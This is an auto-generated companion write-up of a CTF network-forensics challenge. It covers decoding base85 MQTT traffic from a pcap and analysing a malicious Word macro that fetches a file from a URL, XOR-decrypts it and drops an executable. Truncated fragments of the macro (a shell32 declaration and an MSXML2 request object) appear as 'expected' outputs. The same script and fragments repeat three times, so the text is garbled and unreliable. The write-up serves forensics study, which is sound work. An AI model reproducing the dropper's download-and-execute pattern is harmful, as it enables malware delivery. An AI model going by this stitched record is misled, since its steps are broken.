# Trail Writeup - Arkavidia CTF 2025 - HackMD

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-6BEBA4DD93007A09`
> Repository: url/hackmd-io-eac5ad7926
> Original path: https://hackmd.io/@asterrr/ry_S7GXhJe
> Source: https://hackmd.io/@asterrr/ry_S7GXhJe
> License: not stated
> Validation: unverified
> Verification: imported
> Category: forensics

**Category:** `forensics`
**Subcategory:** `network_forensics`
**Platform:** Unknown
**Difficulty:** 

## Description

It's been a month since I lost my fiancé, and I am deeply grateful to you for investigating and providing me with the chronology of events. It seems that God has answered my prayers. According to the police report, the criminal organization was actually in conflict with another group called Stan. Stan successfully carried out a phishing campaign against them. This morning, I received news that the police managed to arrest the broker responsible for launching the phishing campaign and successfully obtained network traffic data from his computer. While it's unlikely that this case will lead me to my fiancé, I can't help but hold on to a sliver of hope. Attachment : 1 pcap file

## Concept

We're given a pcap file with various protocols. Upon analysing the protocol hierarchy and after browsing a bit through the packets, we found interesting MQTT packets, which actually matches the chall description (broker mentioned). We can see that the message's topic is readable and kind of sus. If we see the first publish message, we'll see readable and meaningful text as shown below. Based on this, it's safe to assume that we're on the right track.

## Objective

Reproduce the documented solution for Trail Writeup - Arkavidia CTF 2025 - HackMD and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- parse_mqtt_b85.py
- parse_mqtt_b85.py (command 2)
- parse_mqtt_b85.py (command 3)

## Tools

python, file, dig

## Phases

### analysis: parse_mqtt_b85.py

import pyshark, base64 pcap_file = "Trail.pcapng" cap = pyshark.FileCapture(pcap_file, display_filter="mqtt") for index, packet in enumerate(cap): if hasattr(packet.mqtt, "topic"): print(f"Topic: {packet.mqtt.topic}") if hasattr(packet.mqtt, "msg"): message = "".join(chr(int(byte, 16)) for byte in packet.mqtt.msg.split(":")) if index > 2: message = base64.b85decode(message) print(f"[FRAME #{index + 1}]", message) cap.close() Private Declare PtrSafe Function jksaodijoa Lib "shell32.dll" Alias "Sh

Documented artifact:

Downloading and extracting the archive will give us an ms word file. Do not directly open this, we have to analyze whether the file contains malicious VBA script/macro. Using olevba reveals that there's indeed malicious VBA script that's gonna run everytime user opens the file.

**Expected:** ShowCmd As Long) As Long Private Function oiqweuoqiw(asdjklqwe As String) As String Dim qwieuriqw As Object Set qwieuriqw = CreateObject("MSXML2.

### analysis: parse_mqtt_b85.py (command 2)

import pyshark, base64 pcap_file = "Trail.pcapng" cap = pyshark.FileCapture(pcap_file, display_filter="mqtt") for index, packet in enumerate(cap): if hasattr(packet.mqtt, "topic"): print(f"Topic: {packet.mqtt.topic}") if hasattr(packet.mqtt, "msg"): message = "".join(chr(int(byte, 16)) for byte in packet.mqtt.msg.split(":")) if index > 2: message = base64.b85decode(message) print(f"[FRAME #{index + 1}]", message) cap.close() Private Declare PtrSafe Function jksaodijoa Lib "shell32.dll" Alias "Sh

Documented artifact:
In a nutshell, this script attempts to b64decode `qweqweqweq` that is resulting to an url. Then it tries to GET file from that url and b64decode the content of the file. After that, it does xor decryption to the content using fixed key "1234567890abcdef" and finally store that as `\qweasdzxv.exe`.

All we need to do is do the steps above, except for the last part.

### decrypt_exe.py

**Expected:** ShowCmd As Long) As Long Private Function oiqweuoqiw(asdjklqwe As String) As String Dim qwieuriqw As Object Set qwieuriqw = CreateObject("MSXML2.

### analysis: parse_mqtt_b85.py (command 3)

import pyshark, base64 pcap_file = "Trail.pcapng" cap = pyshark.FileCapture(pcap_file, display_filter="mqtt") for index, packet in enumerate(cap): if hasattr(packet.mqtt, "topic"): print(f"Topic: {packet.mqtt.topic}") if hasattr(packet.mqtt, "msg"): message = "".join(chr(int(byte, 16)) for byte in packet.mqtt.msg.split(":")) if index > 2: message = base64.b85decode(message) print(f"[FRAME #{index + 1}]", message) cap.close() Private Declare PtrSafe Function jksaodijoa Lib "shell32.dll" Alias "Sh

Documented artifact:
## Reversing Executable
The previous step reveals that the file is actually a PE32+ executable. Looking a bit through the content using hex editor also shows python dlls and module. Thus, it's safe to assume that this file is a python-based executable which means if we can extract the pyc, it'll be a lot easier for us to reverse engineer it.

We used [pyinstxtractor](https://pyinstxtractor-web.netlify.app/) and got the de executable. 

As we can see there are many pyd, pyc and python related dll. Among them, there's 1 file with unsual and interesting name `bzmghr.pyc`. We tried Using [pylingual](https://pylingual.io/) to decompile and got interesting code as shown in the next section

## pyc Analysis
### bzmghr.pyc

**Expected:** ShowCmd As Long) As Long Private Function oiqweuoqiw(asdjklqwe As String) As String Dim qwieuriqw As Object Set qwieuriqw = CreateObject("MSXML2.

## Source

- Repository: `url/hackmd-io-eac5ad7926`
- Path: `https://hackmd.io/@asterrr/ry_S7GXhJe`
- Commit: ``
- URL: https://hackmd.io/@asterrr/ry_S7GXhJe

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
